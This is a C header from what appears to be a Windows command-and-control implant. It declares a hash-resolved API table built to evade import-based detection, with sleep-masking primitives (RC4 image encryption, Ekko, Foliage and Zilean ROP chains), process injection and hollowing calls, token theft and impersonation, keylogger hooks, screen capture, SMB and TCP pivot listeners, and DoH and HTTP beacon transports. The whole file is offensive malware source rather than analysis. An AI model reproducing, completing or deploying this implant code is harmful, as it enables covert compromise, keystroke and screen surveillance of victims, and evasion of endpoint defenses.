#ifndef IMPLANT_PIC_API_H
#define IMPLANT_PIC_API_H

/*
 * Runtime import resolution (the PIC substrate).
 *
 * Every Windows API the implant calls goes through the *api* table below —
 * no direct DLL imports anywhere in the core. That is what lets the same
 * sources link two ways:
 *
 *   exe build  - api_init() fills the table with LoadLibraryA/GetProcAddress
 *                (the normal mingw import model still resolves, we just do
 *                it ourselves so both builds share one code path);
 *   PIC build  - api_init() walks the PEB's loaded-module list and resolves
 *                exports by hash, with zero linker imports (-nostdlib).
 *
 * pic_api.h deliberately includes only windows.h-level types. Winsock types
 * come in through the includer's winsock2.h; where a winsock type would be
 * needed here we use UINT_PTR / void* and cast at the call site.
 */

#include <windows.h>
#include <tlhelp32.h>   /* PROCESSENTRY32 (toolhelp process walk) */
#include <iphlpapi.h>   /* IP_ADAPTER_INFO (sysinfo NIC list) */

/* Generated per build by tools/mkhash from src/api_names.def (the ONE list
 * of resolved exports - shared with pic_api.c so the two cannot drift):
 * the salted ROR13-64 hash table (PIC_MOD_*, PIC_HASH_*), the hash
 * functions themselves (pic_hash64/pic_hash64_ci), and the XOR-encoded
 * runtime strings (pic_xor_decode / PIC_XSTR / g_pic_x_*). Lives under
 * $(BUILD)/gen, which the Makefile puts on the include path. */
#include "pic_hash.h"

typedef BOOLEAN(WINAPI *pfn_RtlGenSystemSleep)(BOOLEAN alertable, DWORD ms);
typedef LONG(NTAPI *pfn_NtDelayExecution)(BOOLEAN alertable,
                                          PLARGE_INTEGER delay);
typedef LONG(NTAPI *pfn_NtUnmapViewOfSection)(HANDLE ProcessHandle,
                                              PVOID BaseAddress);
/* Native process query; the class arg is a PROCESSINFOCLASS (windows.h does
 * not pull winternl.h in), passed as a plain int — ABI-identical for an
 * enum-sized parameter. */
typedef LONG(NTAPI *pfn_NtQueryInformationProcess)(
    HANDLE ProcessHandle, INT ProcessInformationClass, PVOID ProcessInformation,
    ULONG ProcessInformationLength, PULONG ReturnLength);

/* ---- sleep obfuscation primitives (sleep_mask.c / sleep_rop.c) ---- */

/* SystemFunction032 - advapi32's undocumented RC4 (a.k.a. Rc4Encrypt).
 * Takes two UNICODE_STRING-shaped descriptors (data, key); symmetric
 * under the same key, so one call encrypts and the next decrypts.
 * Havoc/Ekko/Foliage all call it SysFunc032(&data, &key). */
typedef struct {
    DWORD Length;
    DWORD MaximumLength;
    PVOID Buffer;
} sleep_ustring;
typedef BOOLEAN(WINAPI *pfn_SystemFunction032)(sleep_ustring *data,
                                               sleep_ustring *key);
/* Captures the calling thread's full context (the ROP chains forge
 * theirs from a timer/wait-thread capture). */
typedef void (NTAPI *pfn_RtlCaptureContext)(PCONTEXT context);
/* Restores a forged CONTEXT and jumps to its Rip - the delivery
 * mechanism every ROP sleep chain is built from. */
typedef LONG(NTAPI *pfn_NtContinue)(PCONTEXT context, BOOLEAN alertable);
/* Queues a user APC; the routine receives (ApcContext, Arg1, Arg2) in
 * rcx/rdx/r8 - NtContinue rides it with Alertable=FALSE. */
typedef void (*pfn_apc_routine)(PVOID, PVOID, PVOID);
typedef LONG(NTAPI *pfn_NtQueueApcThread)(HANDLE thread_handle,
                                          pfn_apc_routine apc_routine,
                                          PVOID apc_context, PVOID arg1,
                                          PVOID arg2);
/* Delivers pending user APCs - each foliage chain step returns here to
 * propagate to the next queued step. */
typedef LONG(NTAPI *pfn_NtTestAlert)(void);
/* Signals one event and waits on another atomically: the beacon parks
 * the chain's gate event and waits for its completion in one call. */
typedef LONG(NTAPI *pfn_NtSignalAndWaitForSingleObject)(HANDLE signal_handle,
                                                        HANDLE wait_handle,
                                                        BOOLEAN alertable,
                                                        PLARGE_INTEGER timeout);
/* Thread-pool wait registered against an event with a timeout; the
 * callback fires on signal OR timeout (zilean's delivery - the event
 * itself is never signaled). */
typedef LONG(NTAPI *pfn_RtlRegisterWait)(PHANDLE wait_handle, HANDLE handle,
                                         WAITORTIMERCALLBACK function,
                                         PVOID context, ULONG milliseconds,
                                         ULONG flags);
typedef LONG(NTAPI *pfn_RtlUnregisterWait)(HANDLE wait_handle);
/* Resumes a suspended thread AND sets its alert flag, so APCs queued
 * while suspended are delivered at thread start (foliage). */
typedef LONG(NTAPI *pfn_NtAlertResumeThread)(HANDLE thread_handle,
                                             PULONG previous_suspend_count);

/* kernel32/advapi32/gdi32/user32/iphlpapi exports are stdcall on 32-bit
 * (WINAPI is a no-op on x64, where there is only one convention); the
 * msvcrt CRT export and the ws2_32 slots below stay cdecl. */
typedef struct {
    /* ---- kernel32.dll ---- */
    void   (WINAPI *Sleep)(DWORD ms);
    ULONGLONG (WINAPI *GetTickCount64)(void);
    /* UTC wall clock (kill-date check, main.c): GetTickCount64 alone only
     * counts since boot, so the epoch compare needs the real date. */
    BOOL   (WINAPI *GetSystemTime)(LPSYSTEMTIME);
    DWORD  (WINAPI *GetLastError)(void);
    void   (WINAPI *OutputDebugStringA)(LPCSTR);
    HANDLE (WINAPI *CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T,
                           LPTHREAD_START_ROUTINE, LPVOID, DWORD, DWORD *);
    HANDLE (WINAPI *CreateRemoteThread)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T,
                           LPTHREAD_START_ROUTINE, LPVOID, DWORD, DWORD *);
    HANDLE (WINAPI *OpenThread)(DWORD, BOOL, DWORD);
    DWORD  (WINAPI *SuspendThread)(HANDLE);
    DWORD  (WINAPI *ResumeThread)(HANDLE);
    DWORD  (WINAPI *QueueUserAPC)(PAPCFUNC, HANDLE, ULONG_PTR);
    BOOL   (WINAPI *GetThreadContext)(HANDLE, LPCONTEXT);
    BOOL   (WINAPI *SetThreadContext)(HANDLE, const CONTEXT *);
    BOOL   (WINAPI *CreatePipe)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
    BOOL   (WINAPI *PeekNamedPipe)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD,
                                   LPDWORD);
    DWORD  (WINAPI *WaitForSingleObject)(HANDLE, DWORD);
    DWORD  (WINAPI *WaitForMultipleObjects)(DWORD, const HANDLE *, BOOL, DWORD);
    HANDLE (WINAPI *CreateEventA)(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCSTR);
    BOOL   (WINAPI *SetEvent)(HANDLE);
    BOOL   (WINAPI *ResetEvent)(HANDLE);
    BOOL   (WINAPI *CloseHandle)(HANDLE);
    /* sleep_rop (ekko): the timer queue + timers deliver the chain's
     * forged CONTEXTs via NtContinue. Position is load-bearing. */
    HANDLE (WINAPI *CreateTimerQueue)(void);
    BOOL   (WINAPI *CreateTimerQueueTimer)(PHANDLE, HANDLE,
                                           WAITORTIMERCALLBACK, PVOID, DWORD,
                                           DWORD, ULONG);
    BOOL   (WINAPI *DeleteTimerQueueEx)(HANDLE, HANDLE);
    /* sleep_rop (foliage): the chain's terminal step. */
    void   (WINAPI *ExitThread)(DWORD);
    BOOL   (WINAPI *CreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
                             LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID,
                             LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    HANDLE (WINAPI *OpenProcess)(DWORD, BOOL, DWORD);
    BOOL   (WINAPI *TerminateProcess)(HANDLE, UINT);
    /* run_captured's timeout path: a Job Object with kill-on-close takes
     * the whole child PROCESS TREE down (a grandchild holding a pipe write
     * end would otherwise keep the capture reader threads blocked). The
     * job handle is simply closed - KILL_ON_JOB_CLOSE does the killing. */
    HANDLE (WINAPI *CreateJobObjectA)(LPSECURITY_ATTRIBUTES, LPCSTR);
    /* class is a JOB_OBJECT_INFORMATION_CLASS (int-sized enum; the typedef
     * is not pulled in at this _WIN32_WINNT level - plain int, as with
     * pfn_NtQueryInformationProcess above). */
    BOOL   (WINAPI *SetInformationJobObject)(HANDLE, int, LPVOID, DWORD);
    BOOL   (WINAPI *AssignProcessToJobObject)(HANDLE, HANDLE);
    /* sleep_rop (foliage): kills the chain thread when APC queuing fails
     * half-way. Position is load-bearing. */
    BOOL   (WINAPI *TerminateThread)(HANDLE, DWORD);
    BOOL   (WINAPI *GetExitCodeProcess)(HANDLE, LPDWORD);
    DWORD  (WINAPI *GetCurrentProcessId)(void);
    HANDLE (WINAPI *GetCurrentProcess)(void);
    BOOL   (WINAPI *SetHandleInformation)(HANDLE, DWORD, DWORD);
    HANDLE (WINAPI *CreateToolhelp32Snapshot)(DWORD, DWORD);
    BOOL   (WINAPI *Process32First)(HANDLE, LPPROCESSENTRY32);
    BOOL   (WINAPI *Process32Next)(HANDLE, LPPROCESSENTRY32);
    /* W variants: ps lists process names Unicode-safely (the A variants
     * garble non-ASCII names through the ANSI codepage). */
    BOOL   (WINAPI *Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
    BOOL   (WINAPI *Process32NextW)(HANDLE, LPPROCESSENTRY32W);
    BOOL   (WINAPI *Thread32First)(HANDLE, LPTHREADENTRY32);
    BOOL   (WINAPI *Thread32Next)(HANDLE, LPTHREADENTRY32);
    BOOL   (WINAPI *Module32First)(HANDLE, LPMODULEENTRY32);
    BOOL   (WINAPI *Module32Next)(HANDLE, LPMODULEENTRY32);
    BOOL   (WINAPI *ProcessIdToSessionId)(DWORD, DWORD *);
    HANDLE (WINAPI *GetStdHandle)(DWORD);
    BOOL   (WINAPI *SetStdHandle)(DWORD, HANDLE);
    DWORD  (WINAPI *GetTempPathA)(DWORD, LPSTR);
    BOOL   (WINAPI *GetTempFileNameA)(LPCSTR, LPCSTR, UINT, LPSTR);
    /* W variants: the screenshot temp file's name must be ONE canonical
     * path for GDI+ save, read-back and delete (the A pair + a CP_UTF8
     * conversion mixed codepages and desynced the three). */
    DWORD  (WINAPI *GetTempPathW)(DWORD, LPWSTR);
    BOOL   (WINAPI *GetTempFileNameW)(LPCWSTR, LPCWSTR, UINT, LPWSTR);
    DWORD  (WINAPI *GetCurrentDirectoryA)(DWORD, LPSTR);
    DWORD  (WINAPI *GetCurrentDirectoryW)(DWORD, LPWSTR);
    BOOL   (WINAPI *SetCurrentDirectoryA)(LPCSTR);
    DWORD  (WINAPI *GetModuleFileNameA)(HANDLE, LPSTR, DWORD);
    BOOL   (WINAPI *QueryFullProcessImageNameA)(HANDLE, DWORD, LPSTR, PDWORD);
    HMODULE (WINAPI *GetModuleHandleA)(LPCSTR);
    HMODULE (WINAPI *LoadLibraryA)(LPCSTR);
    BOOL   (WINAPI *FreeLibrary)(HMODULE);
    FARPROC (WINAPI *GetProcAddress)(HMODULE, LPCSTR);
    BOOL   (WINAPI *GetComputerNameA)(LPSTR, LPDWORD);
    BOOL   (WINAPI *GetUserNameA)(LPSTR, LPDWORD);
    void   (WINAPI *GetNativeSystemInfo)(LPSYSTEM_INFO);
    LPVOID (WINAPI *VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    BOOL   (WINAPI *VirtualFree)(LPVOID, SIZE_T, DWORD);
    LPVOID (WINAPI *VirtualAllocEx)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    /* sleep_mask/sleep_rop: flip image-section protections around the
     * masked sleep window. Position is load-bearing. */
    BOOL   (WINAPI *VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    BOOL   (WINAPI *WriteProcessMemory)(HANDLE, LPVOID, LPCVOID, SIZE_T,
                                SIZE_T *);
    int    (WINAPI *MultiByteToWideChar)(UINT, DWORD, LPCCH, int, LPWSTR, int);
    int    (WINAPI *WideCharToMultiByte)(UINT, DWORD, LPCWCH, int, LPSTR, int,
                                  LPCCH, LPBOOL);
    HANDLE (WINAPI *CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES,
                          DWORD, DWORD, HANDLE);
    BOOL   (WINAPI *ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    BOOL   (WINAPI *WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
    BOOL   (WINAPI *GetFileSizeEx)(HANDLE, PLARGE_INTEGER);
    BOOL   (WINAPI *DeleteFileA)(LPCSTR);
    DWORD  (WINAPI *GetFileAttributesA)(LPCSTR);
    BOOL   (WINAPI *SetFileAttributesA)(LPCSTR, DWORD);
    BOOL   (WINAPI *RemoveDirectoryA)(LPCSTR);
    HANDLE (WINAPI *FindFirstFileA)(LPCSTR, LPWIN32_FIND_DATAA);
    BOOL   (WINAPI *FindNextFileA)(HANDLE, LPWIN32_FIND_DATAA);
    HANDLE (WINAPI *FindFirstFileW)(LPCWSTR, LPWIN32_FIND_DATAW);
    BOOL   (WINAPI *FindNextFileW)(HANDLE, LPWIN32_FIND_DATAW);
    BOOL   (WINAPI *FindClose)(HANDLE);
    BOOL   (WINAPI *FileTimeToLocalFileTime)(const FILETIME *, LPFILETIME);
    BOOL   (WINAPI *FileTimeToSystemTime)(const FILETIME *, LPSYSTEMTIME);
    BOOL   (WINAPI *IsWow64Process)(HANDLE, BOOL *);
    /* SMB pivot transport and listener: byte-mode named pipes with
     * overlapped I/O and explicit cancellation. Keep this order aligned
     * with api_names.def (the PIC loader consumes that list). */
    HANDLE (WINAPI *CreateNamedPipeA)(LPCSTR, DWORD, DWORD, DWORD, DWORD,
                                      DWORD, DWORD, LPSECURITY_ATTRIBUTES);
    BOOL   (WINAPI *ConnectNamedPipe)(HANDLE, LPOVERLAPPED);
    BOOL   (WINAPI *DisconnectNamedPipe)(HANDLE);
    BOOL   (WINAPI *CancelIoEx)(HANDLE, LPOVERLAPPED);
    BOOL   (WINAPI *GetOverlappedResult)(HANDLE, LPOVERLAPPED, LPDWORD, BOOL);
    BOOL   (WINAPI *WaitNamedPipeA)(LPCSTR, DWORD);
    HLOCAL (WINAPI *LocalFree)(HLOCAL);

    /* ---- advapi32.dll ---- */
    BOOL   (WINAPI *OpenProcessToken)(HANDLE, DWORD, PHANDLE);
    BOOL   (WINAPI *GetTokenInformation)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID,
                                  DWORD, LPDWORD);
    BOOL   (WINAPI *SetThreadToken)(LPHANDLE, HANDLE);
    BOOL   (WINAPI *DuplicateTokenEx)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES,
                               SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE,
                               PHANDLE);
    BOOL   (WINAPI *CreateProcessAsUserA)(HANDLE, LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
                                   LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID,
                                   LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    BOOL   (WINAPI *LookupPrivilegeNameA)(LPCSTR, PLUID, LPSTR, LPDWORD);
    BOOL   (WINAPI *LookupAccountSidA)(LPCSTR, PSID, LPSTR, LPDWORD, LPSTR,
                                 LPDWORD, PSID_NAME_USE);
    PDWORD (WINAPI *GetSidSubAuthority)(PSID, DWORD);
    PUCHAR (WINAPI *GetSidSubAuthorityCount)(PSID);
    pfn_RtlGenSystemSleep RtlGenSystemSleep;
    /* sleep_mask/sleep_rop: the whole-image RC4 cipher. Position is
     * load-bearing. */
    pfn_SystemFunction032 SystemFunction032;
    /* Optional permissive ACL for a local SMB pivot pipe. */
    BOOL   (WINAPI *ConvertStringSecurityDescriptorToSecurityDescriptorA)(
        LPCSTR, DWORD, PSECURITY_DESCRIPTOR *, PULONG);

    /* ---- ntdll.dll ---- */
    pfn_NtDelayExecution NtDelayExecution;
    pfn_NtUnmapViewOfSection NtUnmapViewOfSection;
    pfn_NtQueryInformationProcess NtQueryInformationProcess;
    /* sleep_rop: context capture + the NtContinue delivery every chain
     * step rides; NtTestAlert propagates foliage step-to-step;
     * NtSignalAndWaitForSingleObject parks the beacon; RtlRegisterWait/
     * RtlUnregisterWait are zilean's delivery; NtAlertResumeThread
     * starts foliage's suspended chain thread alertable. Position is
     * load-bearing. */
    pfn_RtlCaptureContext RtlCaptureContext;
    pfn_NtContinue NtContinue;
    pfn_NtQueueApcThread NtQueueApcThread;
    pfn_NtTestAlert NtTestAlert;
    pfn_NtSignalAndWaitForSingleObject NtSignalAndWaitForSingleObject;
    pfn_RtlRegisterWait RtlRegisterWait;
    pfn_RtlUnregisterWait RtlUnregisterWait;
    pfn_NtAlertResumeThread NtAlertResumeThread;

    /* ---- gdi32.dll / user32.dll (screenshots) ---- */
    HDC    (WINAPI *CreateCompatibleDC)(HDC);
    HBITMAP (WINAPI *CreateCompatibleBitmap)(HDC, int, int);
    HGDIOBJ (WINAPI *SelectObject)(HDC, HGDIOBJ);
    BOOL   (WINAPI *BitBlt)(HDC, int, int, int, int, HDC, int, int, DWORD);
    BOOL   (WINAPI *DeleteDC)(HDC);
    BOOL   (WINAPI *DeleteObject)(HGDIOBJ);
    int    (WINAPI *GetSystemMetrics)(int);
    HDC    (WINAPI *GetDC)(HWND);
    int    (WINAPI *ReleaseDC)(HWND, HDC);

    /* ---- user32.dll (keylog: hook / poll / focus context) ---- */
    HHOOK  (WINAPI *SetWindowsHookExW)(int idHook, HOOKPROC lpfn,
                                       HINSTANCE hMod, DWORD dwThreadId);
    /* The exported CallNextHookEx takes the hook handle first (hook procs
     * pass their own HHOOK or NULL); HOOKPROC itself is (int, WPARAM,
     * LPARAM). */
    LRESULT (WINAPI *CallNextHookEx)(HHOOK, int, WPARAM, LPARAM);
    BOOL   (WINAPI *UnhookWindowsHookEx)(HHOOK);
    BOOL   (WINAPI *PeekMessageW)(LPMSG, HWND, UINT, UINT, UINT);
    SHORT  (WINAPI *GetAsyncKeyState)(int);
    SHORT  (WINAPI *GetKeyState)(int);
    HWND   (WINAPI *GetForegroundWindow)(void);
    int    (WINAPI *GetWindowTextW)(HWND, LPWSTR, int);

    /* ---- iphlpapi.dll (sysinfo; may be absent on stripped hosts) ---- */
    LONG   (WINAPI *GetAdaptersInfo)(PIP_ADAPTER_INFO, PULONG);

    /* ---- msvcrt.dll ---- */
    int    (*stricmp)(const char *, const char *);

    /* ---- ws2_32.dll (SOCKET/sockaddr are UINT_PTR/void* here; call sites
     *      pass real winsock types — see http.c / dns.c / transport.c) ---- */
    int    (*WSAStartup)(WORD, void *);          /* WSADATA* at call sites */
    int    (*WSAGetLastError)(void);
    UINT_PTR (*socket)(int, int, int);
    int    (*connect)(UINT_PTR, void *, int);   /* sockaddr* */
    int    (*send)(UINT_PTR, const char *, int, int);
    int    (*recv)(UINT_PTR, char *, int, int);
    int    (*sendto)(UINT_PTR, const char *, int, int, const void *, int);
    int    (*recvfrom)(UINT_PTR, char *, int, int, void *, int *);
    int    (*setsockopt)(UINT_PTR, int, int, const char *, int);
    int    (*closesocket)(UINT_PTR);
    int    (*inet_pton)(int, const char *, void *); /* in_addr* */
    unsigned short (*htons)(unsigned short);
    /* profile rotation hosts: http.c resolves DNS names through these
     * (hints = const struct addrinfo*, res = struct addrinfo**). */
    int    (*getaddrinfo)(const char *, const char *, const void *, void *);
    void   (*freeaddrinfo)(void *);
    /* pivot.c: the TCP listener side of the beacon->beacon relay. */
    int    (*bind)(UINT_PTR, const void *, int); /* sockaddr* */
    int    (*listen)(UINT_PTR, int);
    UINT_PTR (*accept)(UINT_PTR, void *, void *); /* SOCKET, sockaddr*, int* */

    /* ---- winhttp.dll (DoH transport; http transport's HTTPS variant;
     * HINTERNET is void* here, call sites pass real WinHTTP handles — see
     * doh.c / http.c. The exports are the unsuffixed wide variants:
     * winhttp.dll carries no A/W counterparts, so strings cross over via
     * MultiByteToWideChar at the call sites) ---- */
    void * (*WinHttpOpen)(const wchar_t *, DWORD, const wchar_t *,
                          const wchar_t *, DWORD); /* HINTERNET* */
    void * (*WinHttpConnect)(void *, const wchar_t *, unsigned short,
                             DWORD);               /* HINTERNET*, INTERNET_PORT */
    void * (*WinHttpOpenRequest)(void *, const wchar_t *, const wchar_t *,
                                 const wchar_t *, const wchar_t *,
                                 const wchar_t **, DWORD); /* HINTERNET* */
    int    (*WinHttpSendRequest)(void *, const wchar_t *, DWORD, void *,
                                 DWORD, DWORD, DWORD_PTR);
    int    (*WinHttpWriteData)(void *, const void *, DWORD, DWORD *);
    int    (*WinHttpReceiveResponse)(void *, void *);
    int    (*WinHttpQueryDataAvailable)(void *, DWORD *);
    int    (*WinHttpReadData)(void *, void *, DWORD, DWORD *);
    int    (*WinHttpQueryHeaders)(void *, DWORD, const wchar_t *, void *,
                                  DWORD *, DWORD *);
    int    (*WinHttpSetTimeouts)(void *, int, int, int, int);
    int    (*WinHttpSetOption)(void *, DWORD, void *, DWORD);
    int    (*WinHttpCloseHandle)(void *);
} implant_api;

extern implant_api api;

/* Fills *api*. Exe build: LoadLibraryA + GetProcAddress. PIC build
 * (HALITE_PIC): PEB walk + export hashing. 0 on success. */
int api_init(void);

#endif /* IMPLANT_PIC_API_H */